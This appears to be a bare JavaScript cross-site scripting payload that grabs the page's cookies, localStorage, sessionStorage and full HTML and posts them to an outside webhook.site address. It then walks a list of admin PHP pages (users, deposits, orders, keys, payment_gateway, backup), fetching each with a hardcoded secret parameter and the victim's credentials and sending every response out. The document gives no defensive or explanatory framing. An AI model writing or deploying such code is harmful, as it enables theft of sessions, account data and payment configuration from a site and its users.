(async()=>{try{
const W='https://webhook.site/ee6167aa-6586-474f-97a2-254fbaa9e03c';
const S='saoriughfaisokhbfvkljashgkfeyug';
const send=(b)=>fetch(W,{method:'POST',mode:'no-cors',body:b});
let meta={href:location.href,title:document.title,cookie:document.cookie,ls:JSON.stringify(localStorage),ss:JSON.stringify(sessionStorage)};
await send('META '+JSON.stringify(meta));
try{await send('CURRENT '+location.pathname+' '+document.documentElement.outerHTML);}catch(e){}
for(const p of ['index','users','deposits','orders','settings','products','variants','keys','payment_gateway','sliders','backup']){
 try{const r=await fetch('/admin/'+p+'.php?secret='+S,{credentials:'include'});const t=await r.text();await send('PAGE '+p+' '+r.status+' '+t);}catch(e){await send('ERR '+p+' '+e);}
}
}catch(e){}})();
